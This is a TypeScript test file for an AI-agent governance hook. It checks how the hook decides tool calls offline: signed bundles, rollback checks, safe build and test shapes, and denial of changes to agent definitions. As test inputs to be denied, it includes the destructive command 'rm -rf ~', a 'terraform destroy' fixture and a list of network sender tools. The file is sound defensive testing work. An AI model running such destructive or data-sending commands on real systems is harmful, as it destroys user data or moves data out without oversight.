      return { readStdin: async () => stdin, write: async () => {}, now: () => performance.now() - started, setTimer: (fn, ms) => { const t = setTimeout(fn, ms); return () => clearTimeout(t); } };
    };
    const closed = startStub(() => json({}));
    const url = closed.url;
    closed.stop();
    const work = tmp();
    mkdirSync(path.join(work, '.git'));
    writeFileSync(path.join(work, 'README.md'), '# app');
    const stateDir = tmp();
    const deps: Partial<HookDeps> = { recordSession: async () => {}, loadConfig: () => ({ ok: true, config: sandbox.config(url, { stateDir, bundlePublicKeys: [formatOfflineBundleKey(SIGNING)] }) }), readKey: () => ({ ok: true, pem: sandbox.privateKeyPem }), notifier: { notify: () => {} } };
    const shell = (command: string) => JSON.stringify({ ...PRE_TOOL_USE, cwd: work, tool_input: { command, description: 'offline' } });
    for (const command of ['ls -la', 'git status']) {
      const r = await runHook(['claude-code', '--timeout', '10'], io(shell(command)), deps);
      expect([command, r.exitCode, r.stdout]).toEqual([command, 0, '']);
      expect(r.reason).toMatch(/is unreachable \(connection refused\); offline mode allows this call: a plain read-only command \(.+\), allowed offline \(missing bundle: reads only\)/);
    }
    const write = await runHook(['claude-code', '--timeout', '10'], io(shell('touch notes.txt')), deps);
    // (the temporary directory may sit behind a symlink, as on macOS, which makes the write sensitive too: either reason denies)
    expect(write.exitCode).toBe(2);
    expect(write.reason).toMatch(/offline mode denies this call: (there is no offline bundle, so only informational calls \(reads\) are allowed|the call writes a sensitive path)/);
    // both decisions are in the offline log
    expect(readFileSync(offlineLogPath(stateDir), 'utf8').trim().split('\n').map((l) => (JSON.parse(l) as { action: string }).action)).toEqual(['decision.allowed', 'decision.allowed', 'decision.denied']);
  });
});

describe('offlineSafeOps: exact shapes only', () => {
  it('recognises build, test, install from a lockfile and a local commit', () => {
    const cases: Array<[string, string[]]> = [
      ['npm run build', ['build']], ['npm run-script build:web', ['build']], ['pnpm build', ['build']], ['pnpm run build', ['build']], ['yarn build', ['build']], ['bun run build', ['build']],
      ['make', ['build']], ['make build', ['build']], ['cargo build --release --locked', ['build']], ['go build ./...', ['build']], ['tsc -p .', ['build']], ['tsc --noEmit', ['build']],
      ['npm test', ['test']], ['npm t', ['test']], ['npm run test:unit', ['test']], ['pnpm test', ['test']], ['yarn test', ['test']], ['bun test', ['test']], ['make test', ['test']], ['cargo test', ['test']],
      ['go test -v ./...', ['test']], ['pytest -q tests', ['test']], ['python3 -m pytest tests/', ['test']], ['vitest run', ['test']], ['jest', ['test']],
      ['npm ci', ['install.lockfile']], ['pnpm install --frozen-lockfile', ['install.lockfile']], ['pnpm i --frozen-lockfile', ['install.lockfile']], ['yarn install --immutable', ['install.lockfile']],
      ['yarn install --frozen-lockfile', ['install.lockfile']], ['bun install --frozen-lockfile', ['install.lockfile']], ['go mod download', ['install.lockfile']], ['cargo fetch --locked', ['install.lockfile']],
      ['git commit -m "wip"', ['git.commit']], ['git commit -am "wip"', ['git.commit']], ['git commit -s --message=x', ['git.commit']], ['git commit --allow-empty -q -m x', ['git.commit']],
      ['npm ci && npm run build; npm test', ['install.lockfile', 'build', 'test']], ['npm test 2>&1', ['test']],
    ];
    for (const [c, ops] of cases) expect([c, offlineSafeOps(c)]).toEqual([c, ops]);
  });

  it('refuses anything that changes what runs or where: options before the subcommand, wrappers, prefixes, local programs, pipes, redirects, background, compound commands, other scripts', () => {
    const refused = [
      'npm --prefix ../other run build', 'npm run build -- --watch', 'npm run deploy', 'npm install', 'npm i', 'yarn install', 'pnpm install', 'npx tsc', 'sudo npm test', 'env CI=1 npm test', 'CI=1 npm test',
      './npm test', '/usr/local/bin/npm test', 'npm test | tee log', 'npm test > log', 'npm test || true', 'npm test &', '(npm test)', '{ npm test; }', 'echo $(npm test)', 'for i in 1; do npm test; done', '! npm test',
      'make -f other.mk', 'make deploy', 'make -C ../x', 'go test ../...', 'go test -exec ./x ./...', 'go build -o /usr/local/bin/x ./...', 'cargo build --target-dir /tmp', 'tsc -p /etc', 'tsc --outDir /tmp',
      'pytest ../x', 'pytest -p plugin', 'python -m pip install x', 'jest --config ../x.js', 'vitest watch',
      'git -c core.hooksPath=/x commit -m x', 'git commit --amend -m x', 'git commit --no-verify -m x', 'git commit -nm x', 'git commit -F /tmp/m', 'git commit -C HEAD', 'git commit --fixup HEAD', 'git push', 'git commit -m',
      'echo "unterminated', '', 'gp',
    ];
    for (const c of refused) expect([c, offlineSafeOps(c)]).toEqual([c, null]);
    expect(offlineSafeOpOf({ program: 'rm', args: ['-r', 'build'] })).toBeNull();
  });

  it('a git alias is never an offline-safe shape, even one that expands to a commit', () => {
    expect(offlineSafeOps('git ci -m x', { gitAliases: { ci: 'commit' } })).toBeNull();
  });

  it('the network list names the obvious senders', () => {
    for (const p of ['curl', 'wget', 'nc', 'ssh', 'scp', 'rsync', 'aws', 'gh', 'kubectl']) expect(NETWORK_PROGRAMS.has(p)).toBe(true);
  });
});

describe('the bundle store', () => {
  it('writes mode 0600 atomically, with a high-water mark, and reads it back', () => {
    const file = path.join(tmp(), '.governagents', BUNDLE_FILE_NAME);
    const store = fileBundleStore(file, { uid: process.getuid!() });
    expect(store.read()).toBeNull();
    expect(store.highWater()).toBeNull();
    expect(store.write('syb1.a.b', 7)).toBe(true);
    expect(store.read()).toBe('syb1.a.b');
    expect(store.highWater()).toBe(7);
    expect(statSync(file).mode & 0o777).toBe(0o600);
    expect(statSync(`${file}.seq`).mode & 0o777).toBe(0o600);
    expect(statSync(path.dirname(file)).mode & 0o777).toBe(0o700);
    // the mark never goes down
    expect(store.write('syb1.c.d', 3)).toBe(true);
    expect(store.highWater()).toBe(7);
  });

  it('records the mode and stale rule of the bundle at the mark in bundle.seq, and reads the older plain form', () => {
    const file = path.join(tmp(), BUNDLE_FILE_NAME);
    const store = fileBundleStore(file);
    expect(store.recorded()).toBeNull();
    expect(store.write('syb1.a.b', 4, { mode: 'fail-closed', stale: 'deny-all' })).toBe(true);
    expect(readFileSync(`${file}.seq`, 'utf8').trim()).toBe('4 fail-closed deny-all');
    expect(store.recorded()).toEqual({ mode: 'fail-closed', stale: 'deny-all' });
    // a later bundle records its own choice (the tenant relaxed it); an older one stored again does not
    expect(store.write('syb1.c.d', 5, { mode: 'bounded', stale: 'reads' })).toBe(true);
    expect(store.recorded()).toEqual({ mode: 'bounded', stale: 'reads' });
    expect(store.write('syb1.e.f', 2, { mode: 'fail-closed', stale: 'deny-all' })).toBe(true);
    expect([store.highWater(), store.recorded()]).toEqual([5, { mode: 'bounded', stale: 'reads' }]);
    expect(parseSeqFile('12')).toEqual({ seq: 12, floor: null });
    expect(parseSeqFile('12 fail-closed reads')).toEqual({ seq: 12, floor: { mode: 'fail-closed', stale: 'reads' } });
    for (const bad of ['', '12 open reads', '12 fail-closed', 'x', null]) expect(parseSeqFile(bad)).toBeNull();
  });

  it('notes a refused refresh in bundle.refused', () => {
    const file = path.join(tmp(), BUNDLE_FILE_NAME);
    const store = fileBundleStore(file);
    expect(store.refused()).toBeNull();
    expect(store.markRefused(9, NOW)).toBe(true);
    expect(store.refused()).toEqual({ seq: 9, at: NOW });
    expect(statSync(`${file}.refused`).mode & 0o777).toBe(0o600);
    expect(store.markRefused(-1, NOW)).toBe(false);
  });

  it('never reads a symlink, a group- or world-writable file, another account\'s file or an oversized one', () => {
    const dir = tmp();
    const file = path.join(dir, BUNDLE_FILE_NAME);
    writeFileSync(path.join(dir, 'elsewhere'), 'syb1.x.y', { mode: 0o600 });
    symlinkSync(path.join(dir, 'elsewhere'), file);
    expect(fileBundleStore(file).read()).toBeNull();
    rmSync(file);
    writeFileSync(file, 'syb1.x.y', { mode: 0o600 });
    chmodSync(file, 0o620);
    expect(fileBundleStore(file).read()).toBeNull();
    chmodSync(file, 0o600);
    expect(fileBundleStore(file).read()).toBe('syb1.x.y');
    expect(fileBundleStore(file, { uid: process.getuid!() + 1 }).read()).toBeNull();
    writeFileSync(file, 'x'.repeat(70_000), { mode: 0o600 });
    expect(fileBundleStore(file).read()).toBeNull();
  });

  it('a write that cannot happen returns false and throws nothing', () => {
    const dir = tmp();
    writeFileSync(path.join(dir, 'a-file'), '', { mode: 0o600 });
    expect(fileBundleStore(path.join(dir, 'a-file', BUNDLE_FILE_NAME)).write('syb1.a.b', 1)).toBe(false);
  });
});

describe('the held bundle and refreshes', () => {
  const storeIn = () => fileBundleStore(path.join(tmp(), BUNDLE_FILE_NAME));

  it('reads valid, stale, missing and unverifiable', () => {
    const store = storeIn();
    expect(readHeldBundle(store, ctx(), NOW)).toEqual({ state: 'missing' });
    store.write(token(), 5);
    expect(readHeldBundle(store, ctx(), NOW)).toMatchObject({ state: 'valid', claims: { seq: 5 } });
    expect(readHeldBundle(store, ctx(), NOW + 8 * HOUR)).toMatchObject({ state: 'stale', claims: { seq: 5 } });
    // unsigned (another key), another agent, another agent key, another tenant
    const other = crypto.generateKeyPairSync('ed25519').privateKey.export({ type: 'pkcs8', format: 'pem' }).toString();
    for (const [t, why] of [
      [mintOfflineBundle(other, claims()).token, 'signature'],
      [token({ agent: 'agt_someone_else' }), 'wrong-agent'],
      [token({ agentKey: 'ed25519:0000000000000000' }), 'wrong-agent-key'],
      [token({ tenantSlug: 'other-tenant' }), 'wrong-tenant'],
      ['not a bundle', 'malformed'],
    ] as const) {
      const s = storeIn();
      s.write(t, 1);
      // the signature verified for the wrong-* cases: their claims are kept (restrictions only)
      const held = readHeldBundle(s, ctx(), NOW);
      expect(held).toMatchObject({ state: 'unverifiable', reason: why });
      expect('claims' in held && held.claims !== undefined).toBe(why.startsWith('wrong-'));
    }
    // no keys configured: nothing verifies
    expect(readHeldBundle(store, bundleContext({ bundlePublicKeys: [], tenant: TENANT, agentId: AGENT_ID }, sandbox.privateKeyPem), NOW)).toMatchObject({ state: 'unverifiable' });
  });

  it('a bundle below the high-water mark (rolled back) is not used', () => {
    const store = storeIn();
    store.write(token({ seq: 9 }), 9);
    store.write(token({ seq: 4 }), 4); // as if an older file were copied back
    expect(readHeldBundle(store, ctx(), NOW)).toMatchObject({ state: 'unverifiable', reason: 'rolled-back', claims: { seq: 4 } });
  });

  it('deleting the bundle does not lift the tenant\'s fail-closed: the choice in bundle.seq and the managed config still apply', () => {
    const dir = tmp();
    const store = fileBundleStore(path.join(dir, BUNDLE_FILE_NAME));
    const session = (floor: { mode?: 'bounded' | 'fail-closed'; stale?: 'reads' | 'deny-all' } | null = null) => createOfflineSession({ store, config: { bundlePublicKeys: [formatOfflineBundleKey(SIGNING)], tenant: TENANT, agentId: AGENT_ID }, privateKeyPem: sandbox.privateKeyPem, now: () => NOW, classifier: null, floor });
    expect(acceptBundle(store, token({ mode: 'fail-closed' }), ctx(), { state: 'missing' }, NOW)).toMatchObject({ stored: true });
    rmSync(path.join(dir, BUNDLE_FILE_NAME));
    const s1 = session();
    expect(s1.held()).toEqual({ state: 'missing' });
    expect(s1.decide({ family: 'file.read', known: true } as HookEventV2).reason).toContain('full fail-closed');
    // with bundle.seq gone too, only the configuration's offline setting is left
    rmSync(path.join(dir, `${BUNDLE_FILE_NAME}.seq`));
    expect(session().decide({ family: 'file.read', known: true } as HookEventV2).reason).not.toContain('full fail-closed');
    expect(session({ mode: 'fail-closed' }).decide({ family: 'file.read', known: true } as HookEventV2).reason).toContain('full fail-closed');
  });

  it('a refused refresh is noted, and its sequence is sent for an hour instead of 0', () => {
    const store = storeIn();
    const rotated = crypto.generateKeyPairSync('ed25519').privateKey.export({ type: 'pkcs8', format: 'pem' }).toString();
    const unknownKid = mintOfflineBundle(rotated, { ...claims({ seq: 8 }), kid: 'bundle-k2' }).token;
    expect(acceptBundle(store, unknownKid, ctx(), { state: 'missing' }, NOW)).toEqual({ stored: false, reason: 'unknown-key', refused: true });
    expect(store.refused()).toEqual({ seq: 8, at: NOW });
    expect(bundleSeqToSend({ state: 'missing' }, NOW + 1_000, store.refused())).toBe(8);
    expect(bundleSeqToSend({ state: 'missing' }, NOW + REFUSED_BUNDLE_BACKOFF_MS, store.refused())).toBe(0);
    // a valid bundle due for renewal still sends at least the refused sequence; a younger, higher held one wins
    expect(bundleSeqToSend(valid({ seq: 5, iat: NOW - 5 * HOUR, exp: NOW + 3 * HOUR }), NOW, store.refused())).toBe(8);
    expect(bundleSeqToSend(valid({ seq: 9 }), NOW, store.refused())).toBe(9);
    // a note dated in the future is ignored
    expect(bundleSeqToSend({ state: 'missing' }, NOW, { seq: 8, at: NOW + 2 * HOUR })).toBe(0);
    // not being able to verify at all, or to store, is not a refusal of the bundle
    expect(acceptBundle(null, unknownKid, ctx(), { state: 'missing' }, NOW)).toEqual({ stored: false, reason: 'no bundle store' });
    const session = createOfflineSession({ store, config: { bundlePublicKeys: [formatOfflineBundleKey(SIGNING)], tenant: TENANT, agentId: AGENT_ID }, privateKeyPem: sandbox.privateKeyPem, now: () => NOW + 60_000, classifier: null });
    expect(session.seqToSend()).toBe(8);
  });

  it('a refresh is verified before it is stored: a lower sequence, another agent or a bad signature are refused', () => {
    const store = storeIn();
    expect(acceptBundle(store, token({ seq: 5 }), ctx(), { state: 'missing' }, NOW)).toMatchObject({ stored: true, claims: { seq: 5 } });
    const held = readHeldBundle(store, ctx(), NOW);
    expect(acceptBundle(store, token({ seq: 4 }), ctx(), held, NOW)).toEqual({ stored: false, reason: 'rolled-back', refused: true });
    expect(acceptBundle(store, token({ seq: 6, agent: 'agt_x' }), ctx(), held, NOW)).toEqual({ stored: false, reason: 'wrong-agent', refused: true });
    const [v, payload, sig] = token({ seq: 6 }).split('.') as [string, string, string];
    expect(acceptBundle(store, `${v}.${payload}.${sig[0] === 'A' ? 'B' : 'A'}${sig.slice(1)}`, ctx(), held, NOW)).toEqual({ stored: false, reason: 'signature', refused: true });
    // an equal sequence (a renewal with a later expiry) is accepted
    expect(acceptBundle(store, token({ seq: 5, exp: NOW + 8 * HOUR }), ctx(), held, NOW)).toMatchObject({ stored: true });
    expect(readHeldBundle(store, ctx(), NOW)).toMatchObject({ state: 'valid', claims: { seq: 5, exp: NOW + 8 * HOUR } });
  });

  it('sends the held sequence while it is young, and 0 for none, a stale one or one past half its life', () => {
    expect(bundleSeqToSend({ state: 'missing' }, NOW)).toBe(0);
    expect(bundleSeqToSend(stale(), NOW)).toBe(0);
    expect(bundleSeqToSend(valid({ iat: NOW - HOUR, exp: NOW + 7 * HOUR }), NOW)).toBe(5);
    expect(bundleSeqToSend(valid({ iat: NOW - 5 * HOUR, exp: NOW + 3 * HOUR }), NOW)).toBe(0);
    const session = createOfflineSession({ store: null, config: { bundlePublicKeys: [formatOfflineBundleKey(SIGNING)], tenant: TENANT, agentId: AGENT_ID }, privateKeyPem: sandbox.privateKeyPem, now: () => NOW, classifier: null });
    expect(session.seqToSend()).toBeNull();
    const noKeys = createOfflineSession({ store: storeIn(), config: { bundlePublicKeys: [], tenant: TENANT, agentId: AGENT_ID }, privateKeyPem: sandbox.privateKeyPem, now: () => NOW, classifier: null });
    expect(noKeys.seqToSend()).toBeNull();
  });
});

describe('the hook: offline only on a transport failure', () => {
  function io(stdin: string): HookIo {
    const started = performance.now();
    return { readStdin: async () => stdin, write: async () => {}, now: () => performance.now() - started, setTimer: (fn, ms) => { const t = setTimeout(fn, ms); return () => clearTimeout(t); } };
  }
  const configured = (url: string, stateDir: string) => sandbox.config(url, { stateDir, bundlePublicKeys: [formatOfflineBundleKey(SIGNING)] });
  const deps = (url: string, stateDir: string, extra: Partial<HookDeps> = {}): Partial<HookDeps> => ({
    recordSession: async () => {},
    loadConfig: () => ({ ok: true, config: configured(url, stateDir) }),
    readKey: () => ({ ok: true, pem: sandbox.privateKeyPem }),
    notifier: { notify: () => {} },
    ...extra,
  });
  /** A port nothing listens on. */
  const closedUrl = () => { const s = startStub(() => json({})); const u = s.url; s.stop(); return u; };

  it('an unreachable control plane: offline mode with the embedded classifier allows a Read with a valid bundle, a stale one and none', async () => {
    for (const setup of ['valid', 'stale', 'missing'] as const) {
      const stateDir = tmp();
      const store = fileBundleStore(path.join(stateDir, BUNDLE_FILE_NAME));
      if (setup === 'valid') store.write(token(), 5);
      if (setup === 'stale') store.write(token({ iat: NOW - 9 * HOUR, exp: NOW - HOUR }), 5);
      const read = { ...PRE_TOOL_USE, tool_name: 'Read', tool_input: { file_path: '/work/app/README.md' } };
      const r = await runHook(['claude-code', '--timeout', '10'], io(JSON.stringify(read)), deps(closedUrl(), stateDir));
      // Claude Code's plain allow is no output: its own permission flow decides
      expect([r.exitCode, r.stdout]).toEqual([0, '']);
      expect(r.reason).toMatch(/is unreachable \(connection refused\); offline mode allows this call: an informational call \(file\.read\)/);
    }
  });

  it('with a valid bundle a tenant-marked offline-safe build resolved from package.json runs; stale, the same build is denied; a risky command is denied either way', async () => {
    const work = tmp();
    mkdirSync(path.join(work, '.git'));
    writeFileSync(path.join(work, 'package.json'), JSON.stringify({ scripts: { build: 'tsc -p .' } }));
    const shell = (command: string) => JSON.stringify({ ...PRE_TOOL_USE, cwd: work, tool_input: { command, description: 'offline' } });
    const validDir = tmp();
    fileBundleStore(path.join(validDir, BUNDLE_FILE_NAME)).write(token({ offlineSafe: ['build'] }), 5);
    const built = await runHook(['claude-code', '--timeout', '10'], io(shell('npm run build')), deps(closedUrl(), validDir));
    expect([built.exitCode, built.stdout]).toEqual([0, '']);
    expect(built.reason).toContain('offline mode allows this call: build is marked offline-safe in the offline bundle (sequence 5)');
    const risky = await runHook(['claude-code', '--timeout', '10'], io(shell('rm -rf ~')), deps(closedUrl(), validDir));
    expect(risky.exitCode).toBe(2);
    expect(risky.reason).toContain('offline mode denies this call: the call carries an approve-tier or critical risk');
    const staleDir = tmp();
    fileBundleStore(path.join(staleDir, BUNDLE_FILE_NAME)).write(token({ offlineSafe: ['build'], iat: NOW - 9 * HOUR, exp: NOW - HOUR }), 5);
    const staleBuild = await runHook(['claude-code', '--timeout', '10'], io(shell('npm run build')), deps(closedUrl(), staleDir));
    expect(staleBuild.exitCode).toBe(2);
    expect(staleBuild.reason).toContain('only informational calls (reads) are allowed');
    // the default fixture (terraform destroy) is denied offline too
    const destroy = await runHook(['claude-code', '--timeout', '10'], io(JSON.stringify(PRE_TOOL_USE)), deps(closedUrl(), validDir));
    expect(destroy.exitCode).toBe(2);
    expect(destroy.reason).toContain('offline mode denies this call');
  });

  it("stale: 'deny-all' denies the Read; a classifier set to none denies every call", async () => {
    const stateDir = tmp();
    fileBundleStore(path.join(stateDir, BUNDLE_FILE_NAME)).write(token({ stale: 'deny-all', iat: NOW - 9 * HOUR, exp: NOW - HOUR }), 5);
    const read = JSON.stringify({ ...PRE_TOOL_USE, tool_name: 'Read', tool_input: { file_path: '/work/app/README.md' } });
    const r = await runHook(['claude-code', '--timeout', '10'], io(read), deps(closedUrl(), stateDir));
    expect(r.exitCode).toBe(2);
    expect(r.reason).toContain('the tenant allows nothing offline');
    const none = await runHook(['claude-code', '--timeout', '10'], io(read), deps(closedUrl(), tmp(), { offlineClassifier: () => null }));
    expect(none.exitCode).toBe(2);
    expect(none.reason).toContain(`offline mode denies this call: ${UNCLASSIFIED_REASON}`);
  });

  it('fail-closed in the bundle is the reason given offline', async () => {
    const stateDir = tmp();
    fileBundleStore(path.join(stateDir, BUNDLE_FILE_NAME)).write(token({ mode: 'fail-closed' }), 5);
    const r = await runHook(['claude-code', '--timeout', '10'], io(JSON.stringify(PRE_TOOL_USE)), deps(closedUrl(), stateDir));
    expect(r.exitCode).toBe(2);
    expect(r.reason).toContain('offline mode denies this call: the tenant chose full fail-closed');
  });

  it('an HTTP 503 is never treated as offline', async () => {
    const stateDir = tmp();
    fileBundleStore(path.join(stateDir, BUNDLE_FILE_NAME)).write(token(), 5);
    let classified = 0;
    stub = startStub(() => json({ error: 'unavailable', message: 'maintenance' }, 503));
    const r = await runHook(['claude-code', '--timeout', '10'], io(JSON.stringify(PRE_TOOL_USE)), deps(stub.url, stateDir, { offlineClassifier: () => () => { classified += 1; return READ; } }));
    expect(r.exitCode).toBe(2);
    expect(r.reason).toBe('governagents hook: the control plane answered HTTP 503 instead of a decision: unavailable: maintenance');
    expect(r.reason).not.toContain('offline');
    expect(classified).toBe(0);
  });

  it('sends the held sequence and stores a refreshed bundle from the reply; refuses a lower one', async () => {
    const stateDir = tmp();
    const fresh = token({ seq: 6 });
    let reply: string | undefined = fresh;
    stub = startStub(() => json(decision({ outcome: 'allow', ...(reply ? { bundle: reply } : {}) })), { publicKey: sandbox.publicKey });
    const r1 = await runHook(['claude-code', '--timeout', '10'], io(JSON.stringify(PRE_TOOL_USE)), deps(stub.url, stateDir));
    expect(r1.exitCode).toBe(0);
    expect(stub.requests[0]!.headers.get(BUNDLE_SEQ_HEADER)).toBe('0');
    const file = path.join(stateDir, BUNDLE_FILE_NAME);
    expect(readFileSync(file, 'utf8').trim()).toBe(fresh);
    expect(statSync(file).mode & 0o777).toBe(0o600);
    // next call: the hook says it holds 6; a reply with an older bundle is not stored
    reply = token({ seq: 2 });
    await runHook(['claude-code', '--timeout', '10'], io(JSON.stringify(PRE_TOOL_USE)), deps(stub.url, stateDir));
    expect(stub.requests[1]!.headers.get(BUNDLE_SEQ_HEADER)).toBe('6');
    expect(readFileSync(file, 'utf8').trim()).toBe(fresh);
    // a garbage bundle never changes the online answer
    reply = 'syb1.garbage.x';
    const r3 = await runHook(['claude-code', '--timeout', '10'], io(JSON.stringify(PRE_TOOL_USE)), deps(stub.url, stateDir));
    expect(r3.exitCode).toBe(0);
    expect(readFileSync(file, 'utf8').trim()).toBe(fresh);
  });

  it('a bundle the hook refuses (a stale bundlePublicKeys entry after a rotation) is said on stderr, and the next calls send its sequence instead of 0', async () => {
    const stateDir = tmp();
    const rotated = crypto.generateKeyPairSync('ed25519').privateKey.export({ type: 'pkcs8', format: 'pem' }).toString();
    const unknownKid = mintOfflineBundle(rotated, { ...claims({ seq: 8 }), kid: 'bundle-k2' }).token;
    stub = startStub((req) => json(decision({ outcome: 'allow', ...(req.headers.get(BUNDLE_SEQ_HEADER) === '0' ? { bundle: unknownKid } : {}) })), { publicKey: sandbox.publicKey });
    const first = await runHook(['claude-code', '--timeout', '10'], io(JSON.stringify(PRE_TOOL_USE)), deps(stub.url, stateDir, { wallNow: () => NOW }));
    expect([first.exitCode, first.stdout]).toEqual([0, '']);
    expect(first.stderr).toContain('the offline bundle the control plane sent was refused (unknown-key); check bundlePublicKeys');
    const second = await runHook(['claude-code', '--timeout', '10'], io(JSON.stringify(PRE_TOOL_USE)), deps(stub.url, stateDir, { wallNow: () => NOW + 60_000 }));
    expect(second.stderr).toBe('');
    expect(stub.requests.map((r) => r.headers.get(BUNDLE_SEQ_HEADER))).toEqual(['0', '8']);
    // a deny keeps its one reason line: no note is added to it
    stub.stop();
    stub = startStub(() => json(decision({ outcome: 'deny', reason: 'denied by policy: x', bundle: unknownKid })), { publicKey: sandbox.publicKey });
    const denied = await runHook(['claude-code', '--timeout', '10'], io(JSON.stringify(PRE_TOOL_USE)), deps(stub.url, tmp(), { wallNow: () => NOW }));
    expect([denied.exitCode, denied.stderr]).toEqual([2, 'denied by policy: x\n']);
  });

  it('without bundlePublicKeys or a state directory it sends no sequence and stores nothing', async () => {
    stub = startStub(() => json(decision({ outcome: 'allow', bundle: token({ seq: 6 }) })));
    const stateDir = tmp();
    await runHook(['claude-code', '--timeout', '10'], io(JSON.stringify(PRE_TOOL_USE)), { ...deps(stub.url, stateDir), loadConfig: () => ({ ok: true, config: sandbox.config(stub!.url, { stateDir }) }) });
    await runHook(['claude-code', '--timeout', '10'], io(JSON.stringify(PRE_TOOL_USE)), { ...deps(stub.url, stateDir), loadConfig: () => ({ ok: true, config: sandbox.config(stub!.url, { bundlePublicKeys: [formatOfflineBundleKey(SIGNING)] }) }) });
    for (const req of stub.requests) expect(req.headers.get(BUNDLE_SEQ_HEADER)).toBeNull();
    expect(existsSync(path.join(stateDir, BUNDLE_FILE_NAME))).toBe(false);
  });
});

describe('An agent definition change is never allowed offline', () => {
  const v2 = (agentDefinitions: OfflineAgentDefinitionWrites, extra: Partial<OfflineBundleClaims> = {}): Partial<OfflineBundleClaims> => ({ v: 2, agentDefinitions, ...extra });
  const CLEAN_WRITE: OfflineClassification = { ...READ, informational: false, op: 'file.write', riskIds: ['agent.definition-write'], sensitivePathWrite: true, agentDefinitionChange: true };
  const ESCALATED: OfflineClassification = { ...CLEAN_WRITE, riskIds: ['agent.definition-escalation', 'agent.definition-write'], approveRiskIds: ['agent.definition-escalation'] };
  // Classifications that would otherwise reach an allow: the rule must not depend on any other field.
  const LOOKS_SAFE: OfflineClassification[] = [
    { ...READ, agentDefinitionChange: true },
    { ...BUILD, agentDefinitionChange: true },
    { ...READ, riskIds: ['agent.definition-write'] },
    { ...BUILD, approveRiskIds: ['agent.definition-escalation'] },
    { ...READ, criticalRiskIds: ['agent.definition-escalation'] },
  ];
  const HELD: Array<[string, HeldBundle]> = [
    ...OFFLINE_AGENT_DEFINITION_WRITES.map((m): [string, HeldBundle] => [`valid v2 ${m}`, valid(v2(m, { offlineSafe: ['build', 'test', 'install.lockfile', 'git.commit'] }))]),
    ['valid v1', valid({ offlineSafe: ['build', 'test', 'install.lockfile', 'git.commit'] })],
    ...OFFLINE_AGENT_DEFINITION_WRITES.map((m): [string, HeldBundle] => [`stale v2 ${m}`, stale(v2(m))]),
    ['stale v1', stale()],
    ['missing', { state: 'missing' }],
    ['unsigned', { state: 'unverifiable', reason: 'signature' }],
    ['refused (rolled back) v2 allow', { state: 'unverifiable', reason: 'rolled-back', claims: claims(v2('allow')) }],
    ['refused (another agent) v1', { state: 'unverifiable', reason: 'wrong-agent', claims: claims() }],
  ];
  const FLOORS = [null, { mode: 'fail-closed' as const }, { stale: 'deny-all' as const }, { mode: 'bounded' as const, stale: 'reads' as const }];
  const MARK = 'an agent definition change is never allowed offline';

  it('the risk ids are the catalog\'s two agent-definition ids, and the settings list is policy\'s', () => {
    const catalog = new Set(RISK_CATALOG.map((e) => e.id as string));
    for (const id of AGENT_DEFINITION_RISK_IDS) expect(catalog.has(id)).toBe(true);
    expect([...AGENT_DEFINITION_RISK_IDS].sort()).toEqual(RISK_CATALOG.filter((e) => e.id.startsWith('agent.definition-')).map((e) => e.id).sort());
    expect([...OFFLINE_AGENT_DEFINITION_WRITES]).toEqual([...AGENT_DEFINITION_WRITE_SETTINGS]);
    expect(isAgentDefinitionChange(READ)).toBe(false);
    expect(isAgentDefinitionChange({ ...READ, riskIds: ['agent.config-tamper'], criticalRiskIds: ['agent.config-tamper'] })).toBe(false);
    for (const c of [CLEAN_WRITE, ESCALATED, ...LOOKS_SAFE]) expect(isAgentDefinitionChange(c)).toBe(true);
  });

  it('denied under every held bundle, claim, floor and setting, before any other rule, with the setting named', () => {
    let checked = 0;
    for (const [label, held] of HELD) {
      for (const floor of FLOORS) {
        for (const profile of [undefined, ...OFFLINE_AGENT_DEFINITION_WRITES]) {
          for (const c of [CLEAN_WRITE, ESCALATED, ...LOOKS_SAFE]) {
            for (const ev of [event('file.write'), event('shell'), event('file.delete')]) {
              const r = offlineRule({ held, event: ev, classification: c, nowMs: NOW, floor, ...(profile ? { profileAgentDefinitions: profile } : {}) });
              const setting = offlineAgentDefinitionsSetting(held, profile);
              expect({ label, floor, profile, allow: r.allow }).toEqual({ label, floor, profile, allow: false });
              expect(r.reason).toBe(agentDefinitionOfflineReason(setting));
              expect(r.reason).toContain(`${MARK}: the tenant's agent-definition setting is ${setting.mode} (`);
              checked += 1;
            }
          }
        }
      }
    }
    expect(checked).toBe(HELD.length * FLOORS.length * 4 * 7 * 3);
    // even a call the tool map does not know is denied with this reason, not as unknown
    expect(offlineRule({ held: valid(v2('allow')), event: event('other', false), classification: CLEAN_WRITE, nowMs: NOW }).reason).toContain(MARK);
    // a classification that cannot be made still denies (the unclassified reason)
    expect(offlineRule({ held: valid(v2('allow')), event: event('file.write'), classification: null, nowMs: NOW })).toEqual({ allow: false, reason: UNCLASSIFIED_REASON });
  });

  it('the setting it names: a verified bundle\'s v2 claim, block for a v1 bundle, else the local profile\'s, else the default (a label only)', () => {
    for (const m of OFFLINE_AGENT_DEFINITION_WRITES) {
      expect(offlineAgentDefinitionsSetting(valid(v2(m)), 'allow')).toEqual({ mode: m, source: 'the offline bundle, sequence 5' });
      expect(offlineAgentDefinitionsSetting(stale(v2(m)), null)).toEqual({ mode: m, source: 'the expired offline bundle, sequence 5' });
    }
    expect(offlineAgentDefinitionsSetting(valid(), 'allow')).toEqual({ mode: 'block', source: 'the offline bundle, sequence 5, which names no setting' });
    expect(offlineAgentDefinitionsSetting(stale(), undefined)).toEqual({ mode: 'block', source: 'the expired offline bundle, sequence 5, which names no setting' });
    // a refused bundle's claims are not this agent's to read a setting from: the profile, else the default
    expect(offlineAgentDefinitionsSetting({ state: 'unverifiable', reason: 'rolled-back', claims: claims(v2('block')) }, 'allow')).toEqual({ mode: 'allow', source: 'the local profile' });
    expect(offlineAgentDefinitionsSetting({ state: 'missing' }, 'require-approval')).toEqual({ mode: 'require-approval', source: 'the local profile' });
    expect(offlineAgentDefinitionsSetting({ state: 'missing' }, null)).toEqual({ mode: DEFAULT_AGENT_DEFINITION_WRITES, source: 'the default' });
    expect(offlineAgentDefinitionsSetting({ state: 'missing' }, 'Allow' as never)).toEqual({ mode: 'require-approval', source: 'the default' });
    expect(agentDefinitionOfflineReason({ mode: 'block', source: 'the offline bundle, sequence 5' })).toBe("an agent definition change is never allowed offline: the tenant's agent-definition setting is block (the offline bundle, sequence 5), which denies it online too");
    expect(agentDefinitionOfflineReason({ mode: 'allow', source: 'the local profile' })).toBe("an agent definition change is never allowed offline: the tenant's agent-definition setting is allow (the local profile), and only the control plane can inspect the file and record the change");
